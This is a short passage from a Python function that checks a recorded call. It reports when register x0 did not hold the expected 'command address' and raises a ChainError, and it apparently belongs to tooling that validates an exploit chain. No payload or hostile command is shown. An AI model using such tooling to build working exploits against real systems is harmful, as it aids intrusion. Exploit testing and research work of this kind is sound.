        problems.append("x0 was %#x at the call, not the command "
                        "address %#x" % (arg0, scratch))

    if problems:
        raise ChainError("; ".join(problems))

    return {"events": events, "call": calls[-1]}
